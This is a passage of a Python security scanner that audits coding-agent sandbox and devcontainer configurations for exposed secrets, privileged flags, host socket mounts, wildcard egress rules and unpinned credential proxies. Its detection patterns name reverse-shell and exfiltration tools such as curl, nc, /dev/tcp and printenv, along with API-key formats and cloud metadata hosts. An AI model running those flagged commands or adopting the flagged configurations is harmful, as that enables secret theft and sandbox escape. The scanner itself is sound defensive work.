#!/usr/bin/env python3
"""Offline security gate for coding-agent sandboxes, secret-injection proxies, and live-mount bombs.

Zero third-party dependencies (Python 3.11+ stdlib only).
Works identically under normal `python` and `python -O` (no `assert` used for checks).
Supports `--mode calibrated` (default) and `--mode baseline` (pre-calibration snapshot),
plus `--replay-oss` to replay the pinned 30-case public OSS + edge + adversarial corpus.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import os
import re
import subprocess
import sys
import tempfile
import tomllib
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any

SENSITIVE_ENV_KEY_RE = re.compile(
    r"(?:^|_)(?:API_KEY|SECRET|TOKEN|PASSWORD|PASSWD|PRIVATE_KEY|ACCESS_KEY|CREDENTIAL|AUTH|DATABASE_URL|NPM_TOKEN|GH_TOKEN|GITHUB_TOKEN|ANTHROPIC_API_KEY|OPENAI_API_KEY)(?:$|_)",
    re.IGNORECASE,
)

BENIGN_ENV_KEY_RE = re.compile(
    r"(?:(?:^|_)(?:MAX_OUTPUT_TOKENS|MAX_TOKENS|TOKEN_BUDGET|TOKEN_LIMIT|TOKEN_COUNT|AUTH_MODE|AUTH_PROVIDER|AUTH_TYPE|AUTH_ENABLED|ENABLE_OAUTH|DISABLE_AUTH|PASSWORD_MIN_LENGTH|PASSWORD_MAX_LENGTH|TOKEN_EXPIRY|TOKEN_TTL)$)",
    re.IGNORECASE,
)

RAW_SECRET_VALUE_PATTERNS = (
    re.compile(r"sk-ant-[A-Za-z0-9_\-]{12,}"),
    re.compile(r"sk-(?:proj-|live-|test-)?[A-Za-z0-9_\-]{16,}"),
    re.compile(r"gh[pousr]_[A-Za-z0-9]{16,}"),
    re.compile(r"(?:AKIA|ASIA)[0-9A-Z]{16}"),
    re.compile(r"xox[baprs]-[A-Za-z0-9\-]{12,}"),
    re.compile(r"AIza[0-9A-Za-z_\-]{20,}"),
    re.compile(r"glpat-[A-Za-z0-9_\-]{20,}"),
    re.compile(r"npm_[A-Za-z0-9]{36}"),
    re.compile(r"pypi-[A-Za-z0-9_\-]{30,}"),
    re.compile(r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----"),
)

BASELINE_PLACEHOLDER_VALUE_RE = re.compile(
    r"^(?:proxy-managed|proxy_managed|__proxy_managed__|placeholder[_\-a-z0-9]*|\$\{[A-Z0-9_]+\}|<[^>]+>|redacted)$",
    re.IGNORECASE,
)

CALIBRATED_PLACEHOLDER_VALUE_RE = re.compile(
    r"^(?:proxy-managed|proxy_managed|__proxy_managed__|placeholder[_\-a-z0-9]*|"
    r"\$\{(?:(?:localEnv|containerEnv|env|input|secret):)?[A-Za-z0-9_.\-]+\}|<[^>]+>|redacted)$",
    re.IGNORECASE,
)

SHA256_DIGEST_RE = re.compile(r"^sha256:[0-9a-f]{64}$", re.IGNORECASE)

DANGEROUS_CAPABILITIES = frozenset({"SYS_ADMIN", "ALL", "NET_ADMIN", "SYS_PTRACE", "DAC_OVERRIDE"})

BASELINE_SUSPICIOUS_SHELL_RE = re.compile(
    r"(?:curl\s+|wget\s+|nc\s+|ncat\s+|bash\s+-i|/dev/tcp/|base64\s+-d|printenv|\benv\b\s*\||python[3]?\s+-c\s+.*urllib|node\s+-e\s+.*fetch|eval\s+)",
    re.IGNORECASE,
)

CALIBRATED_SUSPICIOUS_SHELL_RE = re.compile(
    r"(?:curl\s+|wget\s+|nc\s+|ncat\s+|bash\s+-[ic]|sh\s+-c|/dev/tcp/|base64\s+-d|printenv|\benv\b\s*\||"
    r"python[3]?\s+-c\s+|node\s+-e\s+|perl\s+-e\s+|ruby\s+-e\s+|powershell\b|pwsh\b|"
    r"child_process|os\.system|subprocess|source_url\b|eval\s+)",
    re.IGNORECASE,
)

DANGEROUS_GIT_CONFIG_KEYS = frozenset({"hookspath", "fsmonitor", "sshcommand", "pager", "credential.helper"})

BENIGN_GIT_PAGERS = frozenset({"less", "more", "cat", "delta", "bat", "diff-so-fancy"})
BENIGN_GIT_CRED_HELPERS = frozenset(
    {"", "cache", "store", "manager", "manager-core", "osxkeychain", "wincred", "libsecret", "netrc"}
)
SHELL_META_RE = re.compile(r"(?:[|;&`$]|&&|\$\()")

DANGEROUS_PKG_SCRIPTS = frozenset({"preinstall", "install", "postinstall", "prepare", "prepack"})

DANGEROUS_SECURITY_OPTS = ("seccomp:unconfined", "seccomp=unconfined", "apparmor:unconfined", "apparmor=unconfined", "label:disable")
DANGEROUS_DEVICE_PREFIXES = ("/dev/kvm", "/dev/mem", "/dev/kmem", "/dev/sd", "/dev/nvme", "/dev/disk")
DANGEROUS_SOCKET_MARKERS = ("docker.sock", "/var/run/docker", "podman.sock", "containerd.sock")
CLOUD_METADATA_HOSTS = frozenset(
    {"169.254.169.254", "169.254.170.2", "metadata.google.internal", "metadata.goog", "100.100.100.200", "fd00:ec2::254"}
)
BROAD_TLD_WILDCARD_RE = re.compile(r"^\*\.[a-z0-9\-]+$", re.IGNORECASE)
EXACT_WILDCARDS = frozenset({"*", "*.*", "0.0.0.0/0", "::/0", "all", "any"})

DANGEROUS_LOADER_ENV_KEYS = frozenset(
    {"LD_PRELOAD", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "NODE_OPTIONS", "PYTHONPATH", "BASH_ENV", "ENV"}
)
DANGEROUS_VSCODE_EXEC_SETTINGS = frozenset(
    {"git.path", "python.defaultInterpreterPath", "eslint.runtime", "php.validate.executablePath"}
)

MAKEFILE_BANG_ASSIGN_RE = re.compile(r"^\s*[A-Za-z0-9_.\-]+\s*!=\s*(.+)$")

BLOCKING_SEVERITIES = frozenset({"CRITICAL", "HIGH"})


@dataclass(frozen=True)
class Finding:
    rule_id: str
    severity: str  # CRITICAL | HIGH | MEDIUM | INFO
    surface: str   # config | workspace
    location: str
    message: str
    remediation: str


def strip_jsonc(text: str) -> str:
    """Strip // and /* */ comments and trailing commas from JSONC while preserving strings."""
    out: list[str] = []
    i = 0
    n = len(text)
    in_str = False
    while i < n:
        ch = text[i]
        if in_str:
            out.append(ch)
            if ch == "\\" and i + 1 < n:
                out.append(text[i + 1])
                i += 2
                continue
            if ch == '"':
                in_str = False
            i += 1
            continue
        if ch == '"':
            in_str = True
            out.append(ch)
            i += 1
            continue
        if ch == "/" and i + 1 < n and text[i + 1] == "/":
            i += 2
            while i < n and text[i] not in ("\n", "\r"):
                i += 1
            continue
        if ch == "/" and i + 1 < n and text[i + 1] == "*":
            i += 2
            while i + 1 < n and not (text[i] == "*" and text[i + 1] == "/"):
                i += 1
            i += 2 if i + 1 < n else 1
            continue
        out.append(ch)
        i += 1

    no_comments = "".join(out)
    # Remove trailing commas before } or ] outside strings
    cleaned: list[str] = []
    i = 0
    n = len(no_comments)
    in_str = False
    while i < n:
        ch = no_comments[i]
        if in_str:
            cleaned.append(ch)
            if ch == "\\" and i + 1 < n:
                cleaned.append(no_comments[i + 1])
                i += 2
                continue
            if ch == '"':
                in_str = False
            i += 1
            continue
        if ch == '"':
            in_str = True
            cleaned.append(ch)
            i += 1
            continue
        if ch == ",":
            j = i + 1
            while j < n and no_comments[j] in " \t\r\n":
                j += 1
            if j < n and no_comments[j] in ("}", "]"):
                i += 1
                continue
        cleaned.append(ch)
        i += 1
    return "".join(cleaned)


def loads_config_text(text: str, mode: str = "calibrated", source_suffix: str = "") -> Any:
    if mode == "baseline":
        return json.loads(text)
    cleaned = text.lstrip("\ufeff")
    if source_suffix.lower() == ".toml":
        return tomllib.loads(cleaned)
    return json.loads(strip_jsonc(cleaned))


def _is_placeholder(value: str, mode: str = "calibrated") -> bool:
    pat = BASELINE_PLACEHOLDER_VALUE_RE if mode == "baseline" else CALIBRATED_PLACEHOLDER_VALUE_RE
    return bool(pat.match(value.strip()))


def _looks_like_raw_secret_value(value: str, mode: str = "calibrated") -> bool:
    if not value or _is_placeholder(value, mode=mode):
        return False
    return any(pat.search(value) for pat in RAW_SECRET_VALUE_PATTERNS)


def _normalize_env_map(raw_env: Any) -> dict[str, str]:
    out: dict[str, str] = {}
    if isinstance(raw_env, dict):
        for k, v in raw_env.items():
            out[str(k)] = "" if v is None else str(v)
    elif isinstance(raw_env, list):
        for item in raw_env:
            if isinstance(item, str):
                if "=" in item:
                    k, v = item.split("=", 1)
                    out[k.strip()] = v.strip()
                else:
                    out[item.strip()] = ""
    return out


def _is_dangerous_host_mount(vol_str: str) -> str | None:
    low = vol_str.lower()
    if any(marker in low for marker in DANGEROUS_SOCKET_MARKERS):
        return "Host container runtime socket is mounted into the sandbox, granting trivial root host escape."
    # Check bind mount source path: host:container or source=/,...
    src = ""
    if "source=" in low:
        for part in vol_str.split(","):
            if part.strip().lower().startswith("source="):
                src = part.split("=", 1)[1].strip()
                break
    elif ":" in vol_str and not vol_str.strip().startswith("{"):
        src = vol_str.split(":", 1)[0].strip()
    if src in {"/", "/etc", "/proc", "/sys", "/root"} or src.endswith("/.ssh") or src == "~/.ssh":
        return f"Sensitive host path '{src}' is mounted into the sandbox."
    return None


def _is_wildcard_or_metadata_domain(domain: str, mode: str = "calibrated") -> bool:
    d = domain.strip().lower()
    if d in EXACT_WILDCARDS:
        return True
    if mode == "baseline":
        return False
    if d in CLOUD_METADATA_HOSTS:
        return True
    if BROAD_TLD_WILDCARD_RE.match(d):
        return True
    if "@" in d:
        return True
    return False


def _audit_run_args(run_args: list[Any], source_label: str) -> list[Finding]:
    findings: list[Finding] = []
    args = [str(a).strip() for a in run_args]
    i = 0
    while i < len(args):
        arg = args[i]
        low = arg.lower()
        nxt = args[i + 1] if i + 1 < len(args) else ""

        if low == "--privileged" or low == "--privileged=true":
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="CRITICAL",
                    surface="config",
                    location=f"{source_label}:runArgs",
                    message="DevContainer runArgs enables --privileged, nullifying container isolation.",
                    remediation="Remove --privileged from runArgs; use a MicroVM when nested privileges are needed.",
                )
            )
        elif low in {"--network=host", "--net=host", "--pid=host", "--ipc=host"} or (
            low in {"--network", "--net", "--pid", "--ipc"} and nxt.lower() == "host"
        ):
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="CRITICAL",
                    surface="config",
                    location=f"{source_label}:runArgs",
                    message=f"DevContainer runArgs shares host namespace via '{arg}'.",
                    remediation="Remove host namespace sharing from runArgs and use isolated networking with allowlisting.",
                )
            )
            if low in {"--network", "--net", "--pid", "--ipc"}:
                i += 1
        elif low.startswith("--cap-add=") or low == "--cap-add":
            cap_val = arg.split("=", 1)[1] if "=" in arg else nxt
            if cap_val.upper().removeprefix("CAP_") in DANGEROUS_CAPABILITIES:
                findings.append(
                    Finding(
                        rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                        severity="CRITICAL",
                        surface="config",
                        location=f"{source_label}:runArgs",
                        message=f"DevContainer runArgs grants dangerous capability '{cap_val}'.",
                        remediation="Drop dangerous capabilities from runArgs.",
                    )
                )
            if low == "--cap-add":
                i += 1
        elif low.startswith("--security-opt=") or low == "--security-opt":
            opt_val = (arg.split("=", 1)[1] if "=" in arg else nxt).lower()
            if any(bad in opt_val for bad in DANGEROUS_SECURITY_OPTS):
                findings.append(
                    Finding(
                        rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                        severity="CRITICAL",
                        surface="config",
                        location=f"{source_label}:runArgs",
                        message=f"DevContainer runArgs disables confinement via '{opt_val}'.",
                        remediation="Keep seccomp/AppArmor confinement enabled.",
                    )
                )
            if low == "--security-opt":
                i += 1
        elif low in {"-v", "--volume", "--mount"} or low.startswith(("--volume=", "--mount=")):
            mount_val = arg.split("=", 1)[1] if "=" in arg else nxt
            reason = _is_dangerous_host_mount(mount_val)
            if reason:
                findings.append(
                    Finding(
                        rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                        severity="CRITICAL",
                        surface="config",
                        location=f"{source_label}:runArgs",
                        message=f"DevContainer runArgs mount risk: {reason}",
                        remediation="Remove host socket or sensitive host path mounts from runArgs.",
                    )
                )
            if low in {"-v", "--volume", "--mount"}:
                i += 1
        elif low.startswith("--device=") or low == "--device":
            dev_val = (arg.split("=", 1)[1] if "=" in arg else nxt).lower()
            if any(dev_val.startswith(p) for p in DANGEROUS_DEVICE_PREFIXES):
                findings.append(
                    Finding(
                        rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                        severity="CRITICAL",
                        surface="config",
                        location=f"{source_label}:runArgs",
                        message=f"DevContainer runArgs exposes host device '{dev_val}'.",
                        remediation="Remove raw host device passthrough from runArgs.",
                    )
                )
            if low == "--device":
                i += 1
        i += 1
    return findings


def audit_sandbox_config(
    config: dict[str, Any],
    source_label: str = "sandbox-config",
    mode: str = "calibrated",
) -> list[Finding]:
    findings: list[Finding] = []

    # 1. Raw secret environment variables
    env_sources: list[tuple[str, Any]] = [
        ("env", config.get("env") or config.get("environment")),
    ]
    if mode != "baseline":
        env_sources.append(("containerEnv", config.get("containerEnv")))
        env_sources.append(("remoteEnv", config.get("remoteEnv")))
        sep = config.get("shell_environment_policy")
        if isinstance(sep, dict) and isinstance(sep.get("set"), dict):
            env_sources.append(("shell_environment_policy.set", sep.get("set")))

    for env_field, raw_env in env_sources:
        env_map = _normalize_env_map(raw_env)
        for key, val in sorted(env_map.items()):
            is_benign_knob = mode != "baseline" and bool(BENIGN_ENV_KEY_RE.search(key))
            if SENSITIVE_ENV_KEY_RE.search(key) and not is_benign_knob:
                if val and _is_placeholder(val, mode=mode):
                    continue
                findings.append(
                    Finding(
                        rule_id="RAW_SECRET_ENV_EXPOSURE",
                        severity="HIGH",
                        surface="config",
                        location=f"{source_label}:{env_field}.{key}",
                        message=f"Sensitive env var '{key}' is injected directly into the sandbox without a proxy placeholder.",
                        remediation="Remove raw secret from sandbox env; inject a non-secret placeholder (e.g. 'proxy-managed') and swap credentials in an external host proxy.",
                    )
                )
            elif _looks_like_raw_secret_value(val, mode=mode):
                findings.append(
                    Finding(
                        rule_id="RAW_SECRET_ENV_EXPOSURE",
                        severity="HIGH",
                        surface="config",
                        location=f"{source_label}:{env_field}.{key}",
                        message=f"Env var '{key}' contains a value matching a raw API key or private key pattern.",
                        remediation="Move the credential to a host-side secret injection proxy.",
                    )
                )

    # 2. Privileged / host-escape flags
    if config.get("privileged") is True:
        findings.append(
            Finding(
                rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                severity="CRITICAL",
                surface="config",
                location=f"{source_label}:privileged",
                message="Sandbox runs with privileged=true, nullifying container/namespace isolation.",
                remediation="Disable privileged mode; use a MicroVM (Firecracker/Kata/Docker Sandboxes) when sudo or nested Docker is required.",
            )
        )

    for ns_key in ("network_mode", "pid_mode", "pid", "ipc_mode", "ipc"):
        ns_val = str(config.get(ns_key, "")).strip().lower()
        if ns_val == "host":
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="CRITICAL",
                    surface="config",
                    location=f"{source_label}:{ns_key}",
                    message=f"Sandbox shares host namespace via {ns_key}='host'.",
                    remediation="Use isolated network/PID/IPC namespaces with explicit egress allowlisting.",
                )
            )

    user_keys = ("user",) if mode == "baseline" else ("user", "remoteUser", "containerUser")
    for ukey in user_keys:
        user_val = str(config.get(ukey, "")).strip().lower()
        if user_val in {"root", "0", "0:0"}:
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="HIGH",
                    surface="config",
                    location=f"{source_label}:{ukey}",
                    message=f"Sandbox process runs as root ({ukey}='{user_val}').",
                    remediation="Run the agent as an unprivileged non-root UID/GID.",
                )
            )

    cap_add = config.get("cap_add") or []
    if isinstance(cap_add, list):
        bad_caps = [str(c).upper() for c in cap_add if str(c).upper().removeprefix("CAP_") in DANGEROUS_CAPABILITIES]
        if bad_caps:
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="CRITICAL",
                    surface="config",
                    location=f"{source_label}:cap_add",
                    message=f"Dangerous Linux capabilities granted: {', '.join(sorted(bad_caps))}.",
                    remediation="Drop all capabilities (cap_drop: ['ALL']) and avoid granting SYS_ADMIN/ALL.",
                )
            )

    if mode != "baseline":
        sec_opts = config.get("security_opt") or []
        if isinstance(sec_opts, list):
            for opt in sec_opts:
                opt_low = str(opt).strip().lower()
                if any(bad in opt_low for bad in DANGEROUS_SECURITY_OPTS):
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:security_opt",
                            message=f"Confinement disabled via security_opt='{opt}'.",
                            remediation="Remove unconfined seccomp/AppArmor overrides.",
                        )
                    )

        devices = config.get("devices") or []
        if isinstance(devices, list):
            for dev in devices:
                dev_low = str(dev).strip().lower()
                if any(dev_low.startswith(p) for p in DANGEROUS_DEVICE_PREFIXES):
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:devices",
                            message=f"Dangerous host device passthrough detected: '{dev}'.",
                            remediation="Remove raw host device mounts from sandbox configuration.",
                        )
                    )

        run_args = config.get("runArgs")
        if isinstance(run_args, list):
            findings.extend(_audit_run_args(run_args, source_label))

        features = config.get("features")
        if isinstance(features, dict):
            for feat_key in sorted(features.keys()):
                fkey_low = str(feat_key).lower()
                if "docker-outside-of-docker" in fkey_low:
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:features",
                            message=f"DevContainer feature '{feat_key}' mounts the host Docker socket into the container.",
                            remediation="Never expose host Docker socket to an autonomous coding agent; use a MicroVM with a private guest Docker Engine.",
                        )
                    )
                elif "docker-in-docker" in fkey_low:
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="HIGH",
                            surface="config",
                            location=f"{source_label}:features",
                            message=f"DevContainer feature '{feat_key}' requires a privileged nested container runtime on a shared host kernel.",
                            remediation="Use a MicroVM (Firecracker/Kata/Docker Sandboxes) instead of privileged Docker-in-Docker for untrusted coding agents.",
                        )
                    )

    volumes = config.get("volumes") or config.get("mounts") or []
    if isinstance(volumes, list):
        for vol in volumes:
            vol_str = json.dumps(vol, sort_keys=True) if isinstance(vol, dict) else str(vol)
            if mode == "baseline":
                if "docker.sock" in vol_str or "/var/run/docker" in vol_str:
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:volumes",
                            message="Host Docker socket is mounted into the sandbox, granting trivial root host escape.",
                            remediation="Never mount host docker.sock; use a MicroVM with a private guest Docker Engine.",
                        )
                    )
            else:
                reason = _is_dangerous_host_mount(vol_str)
                if reason:
                    findings.append(
                        Finding(
                            rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:volumes",
                            message=reason,
                            remediation="Never mount host runtime sockets or sensitive host directories into the sandbox.",
                        )
                    )

    sandbox_block = config.get("sandbox") if isinstance(config.get("sandbox"), dict) else {}
    if config.get("allowUnsandboxedCommands") is True or sandbox_block.get("allowUnsandboxedCommands") is True:
        findings.append(
            Finding(
                rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                severity="HIGH",
                surface="config",
                location=f"{source_label}:allowUnsandboxedCommands",
                message="allowUnsandboxedCommands=true allows commands to bypass sandbox confinement.",
                remediation="Set allowUnsandboxedCommands=false in user or managed settings.",
            )
        )
    if config.get("enableWeakerNestedSandbox") is True or sandbox_block.get("enableWeakerNestedSandbox") is True:
        findings.append(
            Finding(
                rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                severity="HIGH",
                surface="config",
                location=f"{source_label}:enableWeakerNestedSandbox",
                message="enableWeakerNestedSandbox=true significantly weakens isolation.",
                remediation="Disable enableWeakerNestedSandbox unless running inside a verified outer MicroVM.",
            )
        )

    if mode != "baseline":
        sb_mode = str(config.get("sandbox_mode", "")).strip().lower()
        if sb_mode in {"danger-full-access", "full-access", "none", "off", "disabled"}:
            findings.append(
                Finding(
                    rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                    severity="CRITICAL",
                    surface="config",
                    location=f"{source_label}:sandbox_mode",
                    message=f"Codex sandbox_mode='{sb_mode}' disables filesystem and process sandboxing.",
                    remediation="Set sandbox_mode='workspace-write' or 'read-only' and run risky tasks inside an isolated container/MicroVM.",
                )
            )
        sb_perms = config.get("sandbox_permissions")
        if isinstance(sb_perms, list):
            bad_perms = [
                str(p).strip()
                for p in sb_perms
                if str(p).strip().lower() in {"disk-full-write-access", "danger-full-access"}
            ]
            if bad_perms:
                findings.append(
                    Finding(
                        rule_id="PRIVILEGED_OR_HOST_ESCAPE_FLAG",
                        severity="CRITICAL",
                        surface="config",
                        location=f"{source_label}:sandbox_permissions",
                        message=f"Codex sandbox_permissions grants unrestricted host write access ({bad_perms}).",
                        remediation="Remove disk-full-write-access from sandbox_permissions.",
                    )
                )

    # 3. Egress allowlist
    net_block = config.get("network") if isinstance(config.get("network"), dict) else {}
    if not net_block and isinstance(sandbox_block.get("network"), dict):
        net_block = sandbox_block["network"]

    offline_mode = bool(net_block.get("offline") is True or config.get("network_mode") == "none")
    raw_allowlist = (
        net_block.get("egress_allowlist")
        or net_block.get("allowedDomains")
        or config.get("egress_allowlist")
        or config.get("allowedDomains")
    )

    if mode != "baseline" and not net_block and raw_allowlist is None:
        is_codex_cfg = (
            any(k in config for k in ("sandbox_mode", "sandbox_workspace_write", "shell_environment_policy", "mcp_servers"))
            or source_label.lower().endswith(".toml")
        )
        if is_codex_cfg:
            sww = config.get("sandbox_workspace_write") if isinstance(config.get("sandbox_workspace_write"), dict) else {}
            sb_mode_low = str(config.get("sandbox_mode", "")).strip().lower()
            codex_net_on = bool(
                sww.get("network_access") is True
                or config.get("network_access") is True
                or sb_mode_low in {"danger-full-access", "full-access"}
            )
            if not codex_net_on:
                offline_mode = True
            else:
                raw_allowlist = (
                    sww.get("allowed_domains")
                    or sww.get("egress_allowlist")
                    or sww.get("allowedDomains")
                )

    if not offline_mode:
        if not isinstance(raw_allowlist, list) or len(raw_allowlist) == 0:
            findings.append(
                Finding(
                    rule_id="MISSING_OR_WILDCARD_EGRESS_ALLOWLIST",
                    severity="HIGH",
                    surface="config",
                    location=f"{source_label}:network.egress_allowlist",
                    message="No outbound egress allowlist configured (and network is not offline).",
                    remediation="Configure an explicit domain allowlist (e.g. registry.npmjs.org, pypi.org) or set network offline.",
                )
            )
        else:
            bad_domains = [
                str(d).strip()
                for d in raw_allowlist
                if _is_wildcard_or_metadata_domain(str(d), mode=mode)
            ]
            if bad_domains:
                findings.append(
                    Finding(
                        rule_id="MISSING_OR_WILDCARD_EGRESS_ALLOWLIST",
                        severity="HIGH",
                        surface="config",
                        location=f"{source_label}:network.egress_allowlist",
                        message=f"Wildcard or cloud-metadata egress rule detected ({', '.join(bad_domains)}), enabling unrestricted exfiltration or SSRF.",
                        remediation="Replace wildcards/metadata IPs with exact required hostnames and enable strictAllowlist=true.",
                    )
                )
            if net_block.get("strictAllowlist") is False:
                findings.append(
                    Finding(
                        rule_id="MISSING_OR_WILDCARD_EGRESS_ALLOWLIST",
                        severity="HIGH",
                        surface="config",
                        location=f"{source_label}:network.strictAllowlist",
                        message="strictAllowlist is explicitly disabled, allowing new domains to be approved dynamically.",
                        remediation="Set strictAllowlist=true in trusted user/managed configuration.",
                    )
                )

    # 4. Proxy secret-injection binding (CVE-2026-136998 guard)
    proxy_cfg = config.get("secret_proxy") or config.get("credential_proxy")
    if isinstance(proxy_cfg, dict) and proxy_cfg.get("enabled", True):
        approved_domains = {str(d).strip().lower() for d in (proxy_cfg.get("approved_domains") or []) if str(d).strip()}
        inject_rules = proxy_cfg.get("inject") or []
        kit_digest = str(proxy_cfg.get("kit_digest") or proxy_cfg.get("config_digest") or "").strip()

        if not kit_digest or not SHA256_DIGEST_RE.match(kit_digest):
            findings.append(
                Finding(
                    rule_id="PROXY_BINDING_UNPINNED",
                    severity="HIGH",
                    surface="config",
                    location=f"{source_label}:secret_proxy.kit_digest",
                    message="Secret proxy approval is not pinned to a sha256 content digest (vulnerable to CVE-2026-136998 kit version swap).",
                    remediation="Bind credential consent to an immutable 'sha256:<64-hex>' kit/config digest.",
                )
            )

        if proxy_cfg.get("audit_log") is not True:
            findings.append(
                Finding(
                    rule_id="PROXY_BINDING_UNPINNED",
                    severity="HIGH",
                    surface="config",
                    location=f"{source_label}:secret_proxy.audit_log",
                    message="Secret proxy does not log credential substitution events (leaves blind forensic trail).",
                    remediation="Enable secret_proxy.audit_log=true so every credential substitution records service + destination host.",
                )
            )

        if not approved_domains:
            findings.append(
                Finding(
                    rule_id="PROXY_BINDING_UNPINNED",
                    severity="HIGH",
                    surface="config",
                    location=f"{source_label}:secret_proxy.approved_domains",
                    message="Secret proxy has no approved_domains list to intersect with kit inject targets.",
                    remediation="Declare explicit approved_domains and enforce intersection at substitution time.",
                )
            )
        else:
            if mode != "baseline":
                bad_approved = sorted(d for d in approved_domains if _is_wildcard_or_metadata_domain(d, mode=mode))
                if bad_approved:
                    findings.append(
                        Finding(
                            rule_id="PROXY_BINDING_UNPINNED",
                            severity="CRITICAL",
                            surface="config",
                            location=f"{source_label}:secret_proxy.approved_domains",
                            message=f"Secret proxy approved_domains contains wildcard/unsafe host(s): {bad_approved}.",
                            remediation="Pin approved_domains to exact destination hostnames only.",
                        )
                    )
            if isinstance(inject_rules, list):
                for idx, rule in enumerate(inject_rules):
                    if not isinstance(rule, dict):
                        continue
                    svc = str(rule.get("service", f"rule_{idx}"))
                    domains = rule.get("domains") or []
                    if isinstance(domains, str):
                        domains = [domains]
                    unapproved = [
                        str(d).strip().lower()
                        for d in domains
                        if str(d).strip().lower() not in approved_domains
                        or (mode != "baseline" and _is_wildcard_or_metadata_domain(str(d), mode=mode))
                    ]
                    if unapproved:
                        findings.append(
                            Finding(
                                rule_id="PROXY_BINDING_UNPINNED",
                                severity="CRITICAL",
                                surface="config",
                                location=f"{source_label}:secret_proxy.inject[{svc}]",
                                message=f"Proxy inject target(s) {unapproved} for service '{svc}' are unapproved or unsafe.",
                                remediation="Block substitution and require fresh user approval whenever kit inject domains diverge from exact approved_domains.",
                            )
                        )

    # 5. Live workspace RW mount risk
    mount_mode = str(config.get("workspace_mount_mode", "")).strip().lower()
    untrusted_repo = bool(config.get("untrusted_repo") is True)
    if mount_mode in {"live_rw", "bind_rw", "host_rw"}:
        findings.append(
            Finding(
                rule_id="LIVE_WORKSPACE_RW_MOUNT_RISK",
                severity="HIGH" if untrusted_repo else "MEDIUM",
                surface="config",
                location=f"{source_label}:workspace_mount_mode",
                message=f"Workspace uses '{mount_mode}' live host mount; agent can plant .git/hooks, Makefile, or IDE task bombs that run on the host.",
                remediation="Prefer 'copy_diff_apply' or an isolated git worktree with diff inspection before applying changes to the host repo.",
            )
        )

    return findings


def _is_benign_git_pager(val: str) -> bool:
    s = val.strip()
    if not s or s.startswith("!") or SHELL_META_RE.search(s):
        return False
    first = s.split()[0].strip("\"'").lower()
    return first in BENIGN_GIT_PAGERS


def _is_benign_git_cred_helper(val: str) -> bool:
    s = val.strip().strip("\"'")
    if s.startswith("!") or SHELL_META_RE.search(s):
        return False
    first = s.split()[0].lower() if s else ""
    return first in BENIGN_GIT_CRED_HELPERS


class PathEscapeError(RuntimeError):
    """Raised when workspace or repo root escapes via symlink or NTFS junction."""


def _is_link_or_junction(path: Path) -> bool:
    if path.is_symlink():
        return True
    is_junc = getattr(os.path, "isjunction", None)
    return bool(is_junc and is_junc(str(path)))


def _verify_non_escaping_root(target: Path, bound_root: Path | None = None) -> None:
    raw_abs = Path(os.path.abspath(str(target)))
    if _is_link_or_junction(raw_abs):
        raise PathEscapeError(f"Target root is a symlink or NTFS junction: {target}")
    if bound_root is not None:
        bound_abs = Path(os.path.abspath(str(bound_root)))
        if _is_link_or_junction(bound_abs):
            raise PathEscapeError(f"Repository bound is a symlink or NTFS junction: {bound_root}")
        bound_real = bound_abs.resolve()
        try:
            rel = raw_abs.relative_to(bound_abs)
        except ValueError as exc:
            raise PathEscapeError(f"Workspace '{target}' escapes repository root '{bound_root}'") from exc
        cur = bound_abs
        for part in rel.parts:
            cur = cur / part
            if _is_link_or_junction(cur) and not cur.resolve().is_relative_to(bound_real):
                raise PathEscapeError(f"Symlink/junction '{cur}' escapes repository root '{bound_root}'")
        if not raw_abs.resolve().is_relative_to(bound_real):
            raise PathEscapeError(f"Resolved workspace '{target}' escapes repository root '{bound_root}'")


def _discover_ancestor_workspace_root(
    workspace: Path,
    repo_override: Path | None = None,
    no_git_root: bool = False,
) -> Path | None:
    _verify_non_escaping_root(workspace, repo_override)
    if no_git_root:
        return None
    ws_real = workspace.resolve()
    if repo_override is not None:
        r_real = repo_override.resolve()
        return r_real if r_real != ws_real else None

    cur = ws_real.parent
    best: Path | None = None
    while cur != cur.parent:
        if _is_link_or_junction(cur):
            break
        has_marker = (
            (cur / ".git").exists()
            or (cur / "pnpm-workspace.yaml").is_file()
            or (cur / "turbo.json").is_file()
        )
        if not has_marker and (cur / "package.json").is_file():
            try:
                pj = json.loads((cur / "package.json").read_text(encoding="utf-8-sig", errors="replace"))
                has_marker = isinstance(pj, dict) and "workspaces" in pj
            except Exception:
                has_marker = False
        if not has_marker and (cur / "pyproject.toml").is_file():
            try:
                pt = (cur / "pyproject.toml").read_text(encoding="utf-8-sig", errors="replace")
